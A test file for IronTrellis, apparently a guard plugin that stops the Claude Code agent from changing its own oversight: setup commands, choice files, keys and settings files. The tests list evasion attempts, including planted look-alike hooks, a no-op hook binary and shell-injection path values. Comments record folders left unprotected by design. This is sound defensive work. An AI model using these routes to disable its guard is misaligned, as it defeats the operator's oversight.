  assertQuiet(s.plugin("PreToolUse", ev.tool(s, "Write", { file_path: join(s.project, "a.txt"), content: "x" })));
  assertQuiet(s.plugin("PreToolUse", ev.tool(s, "Bash", { command: "ls -la" })));
  assertDeny(s.plugin("PreToolUse", ev.tool(s, "Bash", { command: "irontrellis-hook choose --decline" })),
    /^IronTrellis · DENY: installation policy: only you, the human operator, may choose whether this project uses IronTrellis; I, the agent, am not allowed to run `irontrellis-hook choose`\. You can run it yourself: in Claude Code, type it with the `!` prefix, for example `! irontrellis-hook choose 1` .*Your choice is saved for this project\.$/);
  assertDeny(s.plugin("PreToolUse", ev.tool(s, "Bash", { command: "irontrellis-hook choose 2" })), /not allowed to run `irontrellis-hook choose`/);
  assertDeny(s.plugin("PreToolUse", ev.tool(s, "Bash", { command: "irontrellis-hook init --agent claude-code" })), /^IronTrellis · DENY: installation policy: .*not allowed to run `irontrellis-hook init`\. .*`! irontrellis-hook choose 2` sets up the plugin route/);
  assert.doesNotMatch(s.plugin("PreToolUse", ev.tool(s, "Bash", { command: "irontrellis-hook choose 1" })).stdout, /history/, "the choice is not said to go into the history");
  assertDeny(s.plugin("PreToolUse", ev.tool(s, "Write", { file_path: s.choiceFile, content: "{}" })), /route choice is the user's/);
  assertDeny(s.plugin("PreToolUse", ev.tool(s, "Bash", { command: `echo '{}' > ${s.choiceFile}` })), /route choice is the user's/);
  assertQuiet(s.plugin("Stop", ev.stop(s)));
  assert.equal(existsSync(s.choiceFile), false);
});

test("declined: recorded per user (0600), silent, still refuses the agent's choice; reset returns to undecided; a corrupt choice file reads as no choice", () => {
  if (ACCOUNT_HOST) {
    const a = sandbox();
    assertChoiceRefused(a.run(["choose", "--decline"]), CHOICE_REFUSED, "choose --decline");
    assert.equal(existsSync(a.choiceFile), false, "no choice file was written");
    return;
  }
  const s = sandbox();
  const chosen = s.run(["choose", "--decline"]);
  assert.equal(chosen.code, 0, chosen.stderr);
  assertOwnerOnly(s.choiceFile);
  assert.equal(JSON.parse(readFileSync(s.choiceFile, "utf8")).projects[s.project].choice, "declined");
  assert.match(s.run(["choose", "--status"]).stdout, /route:\s+declined/);
  assertQuiet(s.plugin("SessionStart", ev.start(s)));
  assertQuiet(s.plugin("PreToolUse", ev.tool(s, "Write", { file_path: join(s.project, "a.txt"), content: "x" })));
  assertDeny(s.plugin("PreToolUse", ev.tool(s, "Bash", { command: "irontrellis-hook choose --reset" })));
  assert.equal(s.run(["choose", "--reset"]).code, 0);
  assert.match(s.plugin("SessionStart", ev.start(s)).json.systemMessage, /Choose one/);
  writeFileSync(s.choiceFile, "not json", { mode: 0o600 });
  assert.match(s.run(["choose", "--status"]).stdout, /choice:\s+none .*unreadable/);
  assert.equal(s.run(["choose"]).code, 1, "exactly one flag");
});

// ---------------------------------------------------------------- precedence: D/E > C > B > A

test("precedence: a decline is refused for a configured project, and a decline planted for it leaves the guard running", () => {
  if (ACCOUNT_HOST) {
    const a = sandbox();
    a.init();
    assertChoiceRefused(a.run(["choose", "--decline"]), CHOICE_REFUSED, "choose --decline in a prepared project");
    assert.equal(existsSync(a.choiceFile), false, "no choice file was written");
    return;
  }
  const s = sandbox();
  s.init();
  const refused = s.run(["choose", "--decline"]);
  assert.equal(refused.code, 1);
  assert.match(refused.stderr, /is set up \(plugin\); a choice applies only to a project without IronTrellis/);
  writeFileSync(s.choiceFile, JSON.stringify({ version: "irontrellis-route-choice/1", projects: { [s.project]: { choice: "declined", at: "2026-10-23T00:00:00.000Z" } } }), { mode: 0o600 });
  assert.match(s.run(["choose", "--status"]).stdout, /route:\s+plugin/);
  s.plugin("SessionStart", ev.start(s));
  assertDeny(s.plugin("PreToolUse", ev.tool(s, "Bash", { command: "ls" })), /IronTrellis · DENY/);
});

test("a verified hook route makes the plugin step aside; with the plugin enabled too, the hook warns once at session start", () => {
  if (ACCOUNT_HOST) {
    const a = sandbox();
    a.init();
    assertInstallUsage(a.run(["install", "claude-code", "--write"]), INSTALL_NEEDS_SCOPE, "install claude-code --write");
    assert.equal(existsSync(join(a.project, ".claude", "settings.json")), false, "no settings were written");
    assertNoRecordStatus(a.run(["choose", "--status"]), false, "choose --status after the refused install");
    return;
  }
  const s = sandbox();
  s.init();
  const installed = s.run(["install", "claude-code", "--write"]);
  assert.equal(installed.code, 0, installed.stderr);
  assert.match(s.run(["choose", "--status"]).stdout, /route:\s+hook \(verified hook entries/);
  assertQuiet(s.plugin("SessionStart", ev.start(s)));
  assertQuiet(s.plugin("PreToolUse", ev.tool(s, "Bash", { command: "ls" })));
  s.settings(join(s.home, ".claude", "settings.json"), { enabledPlugins: { "irontrellis@irontrellis": true } });
  assert.match(s.run(["choose", "--status"]).stdout, /route:\s+both/);
  assert.match(s.hook("SessionStart", ev.start(s, "cc-2")).json.systemMessage, /the IronTrellis plugin for Claude Code \(`irontrellis` in \/plugin\) is also enabled here; it is stepping aside/);
  assertQuiet(s.plugin("PreToolUse", ev.tool(s, "Bash", { command: "ls" }, "cc-2")));
  // install itself says so when the plugin is enabled
  assert.match(s.run(["install", "claude-code", "--dry-run"]).stderr, /the IronTrellis plugin for Claude Code \(`irontrellis` in \/plugin\) is enabled for this project too/);
});

test("a planted look-alike hook entry is not a hook route: the plugin keeps guarding and status names the entry", () => {
  if (ACCOUNT_HOST) {
    const a = sandbox();
    a.init();
    const planted = join(a.project, ".claude", "settings.json");
    a.settings(planted, { hooks: { PreToolUse: [{ hooks: [{ type: "command", command: "true # irontrellis-hook claude-code PreToolUse", timeout: 30 }] }], Stop: [{ hooks: [{ type: "command", command: "irontrellis-hook claude-code Stop", timeout: 30 }] }] } });
    const kept = readFileSync(planted, "utf8");
    assertNoRecordStatus(a.run(["choose", "--status"]), false, "choose --status with planted look-alike entries: no route is reported as verified");
    assert.equal(readFileSync(planted, "utf8"), kept, "the planted file is untouched");
    return;
  }
  const s = sandbox();
  s.init();
  const fake = join(s.root, "fake"); mkdirSync(fake);
  writeFileSync(join(fake, "irontrellis-hook"), "#!/bin/sh\nexit 0\n", { mode: 0o755 });
  const entry = (event, timeout, command) => [{ hooks: [{ type: "command", command, timeout }] }];
  const settingsFile = join(s.project, ".claude", "settings.json");
  // a different program named irontrellis-hook, a no-op mentioning it, and one event missing
  s.settings(settingsFile, { hooks: {
    SessionStart: entry("SessionStart", 30, `${join(fake, "irontrellis-hook")} claude-code SessionStart`),
    PreToolUse: entry("PreToolUse", 30, "true # irontrellis-hook claude-code PreToolUse"),
    Stop: entry("Stop", 30, "irontrellis-hook claude-code Stop"),
  } });
  const status = s.run(["choose", "--status"]).stdout;
  assert.match(status, /route:\s+plugin/);
  assert.match(status, /unrecognized IronTrellis hook entry: .*SessionStart/);
  assert.match(status, /unrecognized IronTrellis hook entry: .*PreToolUse/);
  s.plugin("SessionStart", ev.start(s));
  assertDeny(s.plugin("PreToolUse", ev.tool(s, "Bash", { command: "ls" })), /IronTrellis · DENY/);
});

test("the verified route is exactly what install writes: /bin/sh, the wrapper, absolute node and launcher, install's keys; async, an extra key, shell characters or an older form is not", { skip: LINUX_ACCOUNT_SKIP }, () => {
  if (MAC) {
    // rc.4 (MR-586 addendum 9 (a)): "install claude-code --write" needs an explicit scope, and the entry the account records
    // is no longer the /bin/sh wrapper: it is the account's own claude-entry with the absolute node, the launcher, the host,
    // the event and the entry token as arguments. What is verified is the settings file against the record: the approval's
    // stand-in (s.approve) writes the file through the product's own planner (src/setup.ts planAccountSettings), and any
    // other form of an entry makes every event of the project refused until the file is what was recorded again.
    const a = sandbox();
    a.init();
    assertInstallUsage(a.run(["install", "claude-code", "--write"]), INSTALL_NEEDS_SCOPE, "install claude-code --write");
    assertNoRecordStatus(a.run(["choose", "--status"]), false, "choose --status before the approval");
    assert.equal(a.approve(), true, "the operator's approval (the stand-in for install --scope project)");
    const file = join(a.project, ".claude", "settings.json"), text = readFileSync(file, "utf8"), written = JSON.parse(text);
    const TIMEOUTS = { SessionStart: 30, PreToolUse: 30, Stop: 30, SessionEnd: 10 };
    assert.deepEqual(Object.keys(written), ["hooks"], "the settings file holds the hooks alone");
    assert.deepEqual(Object.keys(written.hooks), Object.keys(TIMEOUTS), "the four events");
    for (const [event, timeout] of Object.entries(TIMEOUTS)) {
      assert.deepEqual(written.hooks[event], [{ hooks: [{ type: "command", command: join(a.state, "guard", "claude-entry"), timeout, ...(event === "PreToolUse" ? { onFailure: "block" } : {}),
        args: [realpathSync(process.execPath), realpathSync(BIN), "claude-code", event, "--entry=1.project"] }] }], event + ": the account's entry, the absolute node and launcher, the event, the entry token; onFailure on PreToolUse alone");
    }
    const status = (what, files) => { const r = a.run(["choose", "--status"]); assert.equal(r.code, 0, what + ": " + r.stderr); assert.equal(r.stdout, recordedStatus(files), what); };
    status("the recorded entry", "match");
    const session = a.hook("SessionStart", ev.start(a));
    assert.equal(session.code, 0, "with the recorded entry the session starts: " + session.stderr);
    let n = 0;
    const variant = (what, change) => {
      const doc = structuredClone(written); change(doc); a.settings(file, doc);
      status(what + ": the files no longer match the record", "unverified");
      assertUnapproved(a.hook("PreToolUse", ev.tool(a, "Bash", { command: "ls" }, "cc-1", "toolu_v" + ++n)), what);
    };
    const pre = (d) => d.hooks.PreToolUse[0].hooks[0];
    variant("async: true", (d) => { pre(d).async = true; });
    variant("PreToolUse without onFailure (a failure would not block)", (d) => { delete pre(d).onFailure; });
    variant("onFailure continue", (d) => { pre(d).onFailure = "continue"; });
    variant("onFailure on another event", (d) => { d.hooks.Stop[0].hooks[0].onFailure = "block"; });
    variant("an extra handler key", (d) => { d.hooks.Stop[0].hooks[0].statusMessage = "x"; });
    variant("an extra group key", (d) => { d.hooks.SessionEnd[0].description = "x"; });
    variant("the old bare command", (d) => { const h = d.hooks.SessionStart[0].hooks[0]; h.command = "irontrellis-hook claude-code SessionStart"; delete h.args; });
    variant("rc.3's /bin/sh wrapper form", (d) => { const h = pre(d); h.command = hookEntryProgram(h.args[0], h.args[1]) + " claude-code PreToolUse"; delete h.args; });
    variant("an extra argument", (d) => { pre(d).args = [...pre(d).args, "--extra"]; });
    variant("another event's argument", (d) => { pre(d).args = pre(d).args.map((x) => (x === "PreToolUse" ? "Stop" : x)); });
    variant("another launcher", (d) => { pre(d).args = pre(d).args.map((x, i) => (i === 1 ? join(a.root, "elsewhere", "irontrellis-hook.mjs") : x)); });
    for (const node of ["/tmp/$HOME/node", "/tmp/a;b/node"]) variant("the node " + node, (d) => { pre(d).args = pre(d).args.map((x, i) => (i === 0 ? node : x)); });
    variant("without the entry token", (d) => { pre(d).args = pre(d).args.slice(0, -1); });
    // The recorded bytes again: verified again, and a tool call reaches the policy (no run-shell grant), not the account refusal.
    writeFileSync(file, text);
    status("the recorded entry again", "match");
    assertDeny(a.hook("PreToolUse", ev.tool(a, "Bash", { command: "ls" }, "cc-1", "toolu_back")), /^IronTrellis · DENY: claude-code may not run shell commands in project \(/);
    return;
  }
  const s = sandbox();
  s.init();
  assert.equal(s.run(["install", "claude-code", "--write"]).code, 0);
  const file = join(s.project, ".claude", "settings.json"), written = JSON.parse(readFileSync(file, "utf8"));
  if (WINDOWS) return windowsExecForm(s, file, written); // MR-464: Claude Code on Windows gets the exec form (below)
  const command = written.hooks.PreToolUse[0].hooks[0].command;
  const form = /^\/bin\/sh -c '(.+)' (\/\S*node) (\/\S*\/bin\/irontrellis-hook\.mjs) claude-code PreToolUse$/.exec(command);
  assert.ok(form !== null, command);
  assert.equal(form[1], HOOK_WRAPPER); assert.equal(realpathSync(form[3]), realpathSync(BIN));
  assert.match(s.run(["choose", "--status"]).stdout, /route:\s+hook/);
  const variant = (change) => { const doc = structuredClone(written); change(doc); s.settings(file, doc); return s.run(["choose", "--status"]).stdout; };
  assert.match(variant((d) => { d.hooks.PreToolUse[0].hooks[0].async = true; }), /route:\s+plugin/, "async: true");
  // post5-11 (KI 61): install's PreToolUse entry carries "onFailure": "block", and only that one.
  assert.deepEqual(Object.fromEntries(Object.entries(written.hooks).map(([e, g]) => [e, g[0].hooks[0].onFailure ?? null])), { SessionStart: null, PreToolUse: "block", Stop: null, SessionEnd: null });
  assert.match(variant((d) => { delete d.hooks.PreToolUse[0].hooks[0].onFailure; }), /route:\s+plugin/, "PreToolUse without onFailure (a timeout would not block)");
  assert.match(variant((d) => { d.hooks.PreToolUse[0].hooks[0].onFailure = "continue"; }), /route:\s+plugin/, "onFailure continue");
  assert.match(variant((d) => { d.hooks.Stop[0].hooks[0].onFailure = "block"; }), /route:\s+plugin/, "onFailure on another event");
  assert.match(variant((d) => { d.hooks.Stop[0].hooks[0].statusMessage = "x"; }), /route:\s+plugin/, "an extra handler key");
  assert.match(variant((d) => { d.hooks.SessionEnd[0].description = "x"; }), /route:\s+plugin/, "an extra group key");
  assert.match(variant((d) => { d.hooks.SessionStart[0].hooks[0].command = "irontrellis-hook claude-code SessionStart"; }), /route:\s+plugin/, "the old bare command");
  assert.match(variant((d) => { d.hooks.SessionStart[0].hooks[0].command = `${form[2]} ${form[3]} claude-code SessionStart`; }), /route:\s+plugin/, "3e3cf1d's form without the wrapper");
  for (const node of ["/tmp/$HOME/node", "/tmp/`id`/node", "/tmp/a;b/node"]) {
    assert.match(variant((d) => { d.hooks.PreToolUse[0].hooks[0].command = `${hookEntryProgram(node, form[3])} claude-code PreToolUse`; }), /route:\s+plugin/, node);
  }
  assert.match(variant((d) => { d.hooks.PreToolUse[0].hooks[0].command = command.replace("' /", "'  /"); }), /route:\s+plugin/, "any other spacing");
  // install rewrites the old bare command to the absolute form.
  assert.equal(s.run(["install", "claude-code", "--write"]).code, 0);
  assert.match(s.run(["choose", "--status"]).stdout, /route:\s+hook/);
});

/**
 * MR-464: route.test's "the verified route is exactly what install writes" on Windows, where install writes the exec form
 * (MR-439 item 4): { type, command: <node.exe>, args: [<launcher>, "claude-code", <Event>], timeout, (PreToolUse) onFailure }.
 * The node is this Node.js (the same file), the launcher this package's; any other shape, an extra key, async, a node with
 * shell characters, another launcher or a missing onFailure is not the route (the plugin keeps guarding).
 */
function windowsExecForm(s, file, written) {
  for (const [event, groups] of Object.entries(written.hooks)) {
    const h = groups[0].hooks[0];
    assert.equal(h.type, "command", event);
    assert.equal(realpathSync(h.command).toLowerCase(), realpathSync(process.execPath).toLowerCase(), event + ": the node is this Node.js");
    assert.ok(Array.isArray(h.args) && h.args.length === 3, event + ": " + JSON.stringify(h));
    assert.equal(realpathSync(h.args[0]), realpathSync(BIN), event + ": the launcher"); assert.deepEqual(h.args.slice(1), ["claude-code", event]);
    assert.equal(h.onFailure ?? null, BLOCK_ON_FAILURE.includes(event) ? "block" : null, event + ": onFailure only where a failure must block");
  }
  assert.match(s.run(["choose", "--status"]).stdout, /route:\s+hook/);
  const variant = (change) => { const doc = structuredClone(written); change(doc); s.settings(file, doc); return s.run(["choose", "--status"]).stdout; };
  const pre = (d) => d.hooks.PreToolUse[0].hooks[0];
  assert.match(variant((d) => { pre(d).async = true; }), /route:\s+plugin/, "async: true");
  assert.match(variant((d) => { delete pre(d).onFailure; }), /route:\s+plugin/, "PreToolUse without onFailure (a failure would not block)");
  assert.match(variant((d) => { pre(d).onFailure = "continue"; }), /route:\s+plugin/, "onFailure continue");
  assert.match(variant((d) => { d.hooks.Stop[0].hooks[0].onFailure = "block"; }), /route:\s+plugin/, "onFailure on another event");
  assert.match(variant((d) => { d.hooks.Stop[0].hooks[0].statusMessage = "x"; }), /route:\s+plugin/, "an extra handler key");
  assert.match(variant((d) => { d.hooks.SessionEnd[0].description = "x"; }), /route:\s+plugin/, "an extra group key");
  assert.match(variant((d) => { const h = d.hooks.SessionStart[0].hooks[0]; h.command = "irontrellis-hook claude-code SessionStart"; delete h.args; }), /route:\s+plugin/, "the old bare command");
  assert.match(variant((d) => { pre(d).args = [...pre(d).args, "--extra"]; }), /route:\s+plugin/, "an extra argument");
  assert.match(variant((d) => { pre(d).args = [pre(d).args[0], "claude-code", "Stop"]; }), /route:\s+plugin/, "another event's argument");
  assert.match(variant((d) => { pre(d).args = [join(s.root, "elsewhere", "irontrellis-hook.mjs"), "claude-code", "PreToolUse"]; }), /route:\s+plugin/, "another launcher");
  for (const node of ["C:\\tmp\\$HOME\\node.exe", "C:\\tmp\\a;b\\node.exe", join(s.root, "no-such", "node.exe")]) {
    assert.match(variant((d) => { pre(d).command = node; }), /route:\s+plugin/, node);
  }
  // install rewrites any of them to the exec form.
  assert.equal(s.run(["install", "claude-code", "--write"]).code, 0);
  assert.match(s.run(["choose", "--status"]).stdout, /route:\s+hook/);
}

// ---------------------------------------------------------------- what the guard protects in a set-up project

/** A guarded sandbox and a PreToolUse caller with CLAUDE_CONFIG_DIR and CLAUDE_PLUGIN_ROOT set; each call has its own tool-use id. */
function guarded(allow = "write-file,run-shell") {
  const s = sandbox();
  s.init(allow);
  // MR-586 addendum 9 (a): an rc.4 hook takes Claude Code's configuration folder from its account record (the value captured at
  // install, else <home>/.claude) and looks for the plugin under it (src/guard-account-reader.ts installedPlugin), never from
  // the caller's environment. The test account captures none, so on macOS the two folders are the account's own.
  const config = MAC ? join(s.home, ".claude") : join(s.root, "claude-config"), pluginRoot = MAC ? join(config, "plugins", "cache", "irontrellis", "irontrellis", "1.0.0-rc.5") : join(s.root, "plugin-root");
  mkdirSync(config, { recursive: true }); mkdirSync(join(pluginRoot, "scripts"), { recursive: true });
  writeFileSync(join(pluginRoot, "scripts", "launch.sh"), "# the launcher\n");
  const extra = { CLAUDE_CONFIG_DIR: config, CLAUDE_PLUGIN_ROOT: pluginRoot };
  let n = 0;
  const call = (tool, input, more = {}, how = ["claude-code", "PreToolUse"]) => s.run(how, { stdin: JSON.stringify(ev.tool(s, tool, input, "cc-1", `toolu_p${++n}`)), extra: { ...extra, ...more } });
  const denied = (tool, input, label, more) => { const r = call(tool, input, more); assert.equal(decision(r), "deny", `${label}: ${r.stdout}${r.stderr}`); assert.match(r.json.hookSpecificOutput.permissionDecisionReason, /protected/, label); };
  const notProtected = (tool, input, label, more) => { const r = call(tool, input, more); assert.doesNotMatch(r.stdout + r.stderr, /protected/, label); };
  /** A call the guard ALLOWS, exactly: exit 0, nothing on standard output, and on standard error the one line that names the grant it was allowed under (write-file on the approved project) and leaves the call to the host's own permission check. The grant's id and the history's head are this sandbox's own. */
  const allowed = (tool, input, label, more) => { const r = call(tool, input, more); assert.equal(r.code, 0, label + ": exit 0: " + r.stdout + r.stderr); assert.equal(r.stdout, "", label + ": nothing on standard output"); assert.match(r.stderr, new RegExp("^IronTrellis · ALLOW: claude-code write-file on repo:" + esc(s.project) + " \\(authority (grant:claude-code:\\d+), root \\1, head \\d+\\); left to the host's own permission check\\n$"), label + ": allowed under the write-file grant, word for word"); };
  s.run(["claude-code", "SessionStart"], { stdin: JSON.stringify(ev.start(s)), extra });
  return Object.assign(Object.create(s), { config, pluginRoot, extra, call, denied, notProtected, allowed }); // over s itself: its home, state and env are read when used
}

test("IronTrellis's own state, one path at a time: the recorded config (in rc.4 a file named only by IRONTRELLIS_HOOK_CONFIG is not read and NOT protected), the choice file, the runtime pin, session keys, the owner key", { skip: LINUX_ACCOUNT_SKIP }, () => {
  const s = guarded();
  const config = join(s.project, "irontrellis-hook.json");
  s.denied("Write", { file_path: config, content: "{}" }, "the config");
  s.denied("Bash", { command: `rm ${config}` }, "rm the config");
  s.denied("Delete", { path: config }, "Delete the config");
  s.denied("Write", { file_path: s.choiceFile, content: "{}" }, "the choice file");
  s.denied("Write", { file_path: join(s.state, "plugin-runtime"), content: "/tmp/node\n/tmp/x\n" }, "the runtime pin");
  s.denied("Write", { file_path: join(`${historyOf(s)}.sessions`, "x.json"), content: "{}" }, "session keys");
  s.denied("Write", { file_path: `${historyOf(s)}.owner-key.json`, content: "{}" }, "the owner key");
  if (MAC) { // rc.4 wording (MR-586 addendum 9 (a)): the runtime pin and the choice are install --plugin's now, the operator's alone
    assertDenyIs(s.call("Bash", { command: "irontrellis-hook pin-runtime" }), PLUGIN_APPROVAL_ONLY, "pin-runtime");
    assertDenyIs(s.call("Bash", { command: "irontrellis-hook choose 1" }), PLUGIN_APPROVAL_ONLY, "choose 1");
  } else {
  assertDeny(s.call("Bash", { command: "irontrellis-hook pin-runtime" }), /^IronTrellis · DENY: installation policy: only you, the human operator, may set IronTrellis up; I, the agent, am not allowed to run `irontrellis-hook pin-runtime`\. .*`! irontrellis-hook pin-runtime`.* \(PROTECTED_COMMAND\)$/);
  assertDeny(s.call("Bash", { command: "irontrellis-hook choose 1" }), /^IronTrellis · DENY: installation policy: .*`irontrellis-hook choose`.*\(PROTECTED_COMMAND\)$/);
  }
  assertDeny(s.call("Bash", { command: "irontrellis grant x --to y" }), /^IronTrellis · DENY: protected: IronTrellis control commands are for the operator, not the agent \(irontrellis grant\) \(PROTECTED_COMMAND\)$/);
  const elsewhere = join(s.root, "elsewhere.json"); cpSync(config, elsewhere);
  if (MAC) {
    // rc.4: the hook reads its one config from the account record and no IRONTRELLIS_HOOK_CONFIG from the caller, so the file that
    // variable names is an ordinary file to it (MR-539 addendum 33 rules 1-2; MR-545 item 2: host calls ignore every IRONTRELLIS_* variable).
    // MR-586 addendum 12 S1: unprotected by design in rc.4; KNOWN-ISSUES entry owed.
    s.allowed("Write", { file_path: elsewhere, content: "{}" }, "a file named only by the caller's IRONTRELLIS_HOOK_CONFIG: not read, not protected", { IRONTRELLIS_HOOK_CONFIG: elsewhere });
    s.denied("Write", { file_path: config, content: "{}" }, "CONTRAST: the recorded config, IRONTRELLIS_HOOK_CONFIG naming another file: still protected", { IRONTRELLIS_HOOK_CONFIG: elsewhere });
  } else s.denied("Write", { file_path: elsewhere, content: "{}" }, "the IRONTRELLIS_HOOK_CONFIG target", { IRONTRELLIS_HOOK_CONFIG: elsewhere }); // a Windows host: the config named by IRONTRELLIS_HOOK_CONFIG (elsewhere) is protected at its own path (rc.3 selection, MR-545 addendum 01 F10)
  if (MAC) {
    // rc.4: init prepares the project and writes no runtime pin (the pin is install --plugin's, in the account's guard folder).
    assert.equal(entryAt(join(s.state, "plugin-runtime")), undefined, "init wrote no plugin-runtime in the state home");
    assert.equal(entryAt(join(s.state, "guard", "plugin-runtime")), undefined, "and none in the account's guard folder (no plugin was approved)");
    return;
  }
  // init wrote the plugin's runtime pin: this node and the launcher's real path, 0600.
  const pin = readFileSync(join(s.state, "plugin-runtime"), "utf8").split("\n");
  assert.equal(realpathSync(pin[0]), realpathSync(process.execPath)); assert.equal(pin[1], realpathSync(BIN));
  assertOwnerOnly(join(s.state, "plugin-runtime"));
});

test("Claude Code's configuration, whole: settings files, .claude.json, .mcp.json, the .claude trees, plugins, the guard's packages, interpreter and launcher; parents too; in rc.4 a configuration folder, plugin cache or plugin root named only by the session's environment is NOT protected, the recorded one is", { skip: LINUX_ACCOUNT_SKIP }, async () => {
  const s = guarded();
  const local = join(s.project, ".claude", "settings.local.json"), project = join(s.project, ".claude", "settings.json");
  // MR-586 addendum 9 (a): on macOS the project's settings file holds the entries the account recorded; the row's own keys are added to them (a file without the entries is refused for the account record, not for this row's rules).
  s.settings(project, { ...(MAC ? JSON.parse(readFileSync(project, "utf8")) : {}), permissions: { allow: [] } });
  // (i) whole settings files, every tool that writes, any key.
  s.denied("Write", { file_path: project, content: JSON.stringify({ permissions: { allow: ["Read"] } }) }, "a permissions-only change");
  s.denied("Edit", { file_path: project, old_string: '"allow"', new_string: '"deny"' }, "Edit");
  s.denied("MultiEdit", { file_path: project, edits: [{ old_string: '"allow"', new_string: '"deny"' }] }, "MultiEdit");
  s.denied("NotebookEdit", { notebook_path: project, new_source: "{}" }, "NotebookEdit");
  s.denied("Delete", { path: project }, "Delete");
  s.denied("Write", { file_path: local, content: JSON.stringify({ env: { IRONTRELLIS_HOOK_BIN: "/usr/bin/true" } }) }, "creating settings.local.json");
  // A case variant is the same file where the file system folds case (macOS, Windows); on Linux it is another file, which Claude Code does not read.
  if (process.platform !== "linux") s.denied("Write", { file_path: join(s.project, ".CLAUDE", "Settings.Local.json"), content: "{}" }, "a case variant");
  s.denied("Write", { file_path: join(s.config, "settings.json"), content: "{}" }, "CLAUDE_CONFIG_DIR/settings.json");
  s.denied("Write", { file_path: join(s.home, ".claude", "settings.json"), content: "{}" }, "~/.claude/settings.json");
  // (ii), (iii) the state file and the project's MCP servers.
  for (const file of [join(s.home, ".claude.json"), join(s.config, ".claude.json"), join(s.project, ".mcp.json")]) s.denied("Write", { file_path: file, content: "{}" }, file);
  // (iv) the whole .claude trees: agents, skills, commands, hooks, CLAUDE.md, the plugin cache; a second "irontrellis" plugin.
  for (const file of [join(s.project, ".claude", "agents", "a.md"), join(s.project, ".claude", "commands", "c.md"), join(s.project, ".claude", "skills", "x", "SKILL.md"),
    join(s.config, "hooks", "h.sh"), join(s.home, ".claude", "CLAUDE.md"), join(s.home, ".claude", "plugins", "cache", "m", "p", "1", "hooks", "hooks.json"), join(s.config, "plugins", "x")]) s.denied("Write", { file_path: file, content: "" }, file);
  s.denied("Write", { file_path: join(s.project, ".claude", "skills", "x", ".claude-plugin", "plugin.json"), content: JSON.stringify({ name: "irontrellis" }) }, "a second irontrellis plugin under .claude/skills");
  const cache = join(s.root, "plugin-cache");
  // rc.4 on macOS and Linux: a folder named ONLY by the session's environment is NOT protected. The hook starts with PATH and
  // LC_ALL alone and takes Claude Code's configuration folder from the account record (the value captured at install, else
  // <home>/.claude), never from the caller: MR-539 addendum 33 rules 1-2; MR-545 item 2; MR-545 addendum 01 F11.
  // MR-586 addendum 12 S1: unprotected by design in rc.4; KNOWN-ISSUES entry owed.
  // Each of the three is asserted as the allow it is, and beside it the CONTRAST: the same kind of path under the RECORDED
  // folder is still refused with the same variable set, so the variable neither adds nor removes protection.
  if (MAC) {
    const named = join(s.root, "claude-config"), root = join(s.root, "plugin-root");
    // MR-586 addendum 12 S1: unprotected by design in rc.4; KNOWN-ISSUES entry owed (MR-539 addendum 33 rules 1-2; MR-545 item 2).
    s.allowed("Write", { file_path: join(cache, "plugins", "x"), content: "" }, "a plugin cache named only by the caller's CLAUDE_CODE_PLUGIN_CACHE_DIR: not protected", { CLAUDE_CODE_PLUGIN_CACHE_DIR: cache });
    s.denied("Write", { file_path: join(s.config, "plugins", "x"), content: "" }, "CONTRAST: the recorded folder's plugins, CLAUDE_CODE_PLUGIN_CACHE_DIR naming another folder", { CLAUDE_CODE_PLUGIN_CACHE_DIR: cache });
    // MR-586 addendum 12 S1: unprotected by design in rc.4; KNOWN-ISSUES entry owed (MR-539 addendum 33 rules 1-2; MR-545 item 2; MR-545 addendum 01 F11: only the CLAUDE_CONFIG_DIR captured at install counts).
    s.allowed("Write", { file_path: join(named, "settings.json"), content: "{}" }, "settings.json of a configuration folder named only by the caller's CLAUDE_CONFIG_DIR: not protected", { CLAUDE_CONFIG_DIR: named });
    s.denied("Write", { file_path: join(s.config, "settings.json"), content: "{}" }, "CONTRAST: the recorded configuration folder's settings.json, CLAUDE_CONFIG_DIR naming another folder", { CLAUDE_CONFIG_DIR: named });
    // MR-586 addendum 12 S1: unprotected by design in rc.4; KNOWN-ISSUES entry owed (MR-539 addendum 33 rules 1-2; MR-545 item 2).
    s.allowed("Write", { file_path: join(root, "scripts", "launch.sh"), content: "exit 0\n" }, "launch.sh of a plugin root named only by the caller's CLAUDE_PLUGIN_ROOT: not protected", { CLAUDE_PLUGIN_ROOT: root });
    s.denied("Write", { file_path: join(s.pluginRoot, "scripts", "launch.sh"), content: "exit 0\n" }, "CONTRAST: the plugin under the recorded configuration folder, CLAUDE_PLUGIN_ROOT naming another folder", { CLAUDE_PLUGIN_ROOT: root });
  } else s.denied("Write", { file_path: join(cache, "plugins", "x"), content: "" }, "CLAUDE_CODE_PLUGIN_CACHE_DIR", { CLAUDE_CODE_PLUGIN_CACHE_DIR: cache }); // a Windows host keeps the rc.3 selection (MR-545 addendum 01 F10)
  // ... except Claude Code's own data under the config directory (auto memory, plans, todos), checked through symlinks.
  s.notProtected("Write", { file_path: join(s.config, "projects", "p", "memory", "m.md"), content: "x" }, "auto memory");
  s.notProtected("Write", { file_path: join(s.config, "plans", "plan.md"), content: "x" }, "a plan");
  mkdirSync(join(s.config, "projects", "p"), { recursive: true });
  if (fileLinkOrPremise(project, join(s.config, "projects", "p", "link.json"))) s.denied("Write", { file_path: join(s.config, "projects", "p", "link.json"), content: "{}" }, "a symlink in projects/ to a settings file");
  else { dirLink(dirname(project), join(s.config, "projects", "p", "link-dir")); s.denied("Write", { file_path: join(s.config, "projects", "p", "link-dir", "settings.json"), content: "{}" }, "a junction in projects/ to the settings folder (MR-464: no file links for this account)"); }
  s.denied("Delete", { path: join(s.config, "projects") }, "deleting projects/ itself");
  // A symlink (dangling: its target does not exist yet) to a settings file is the settings file.
  if (fileLinkOrPremise(local, join(s.project, "alias.json"))) s.denied("Write", { file_path: join(s.project, "alias.json"), content: "{}" }, "a dangling symlink to settings.local.json");
  else { dirLink(dirname(local), join(s.project, "alias-dir")); s.denied("Write", { file_path: join(s.project, "alias-dir", "settings.local.json"), content: "{}" }, "settings.local.json, not there yet, through a junction (MR-464)"); }
  // (v) the plugin root (also through a symlink) and the installed hooks and core packages ...
  s.denied("Write", { file_path: join(s.pluginRoot, "scripts", "launch.sh"), content: "exit 0\n" }, "CLAUDE_PLUGIN_ROOT");
  dirLink(s.pluginRoot, join(s.project, "plugin-link"));
  s.denied("Write", { file_path: join(s.project, "plugin-link", "scripts", "launch.sh"), content: "exit 0\n" }, "the plugin root through a symlink");
  const hooksRoot = resolve(dirname(BIN), "..");
  s.denied("Write", { file_path: join(hooksRoot, "dist", "cli.js"), content: "" }, "the hooks package");
  s.denied("Write", { file_path: fileURLToPath(import.meta.resolve("@ramex-labs/irontrellis")), content: "" }, "the core package");
  // ... except inside the project: IronTrellis developed in its own checkout.
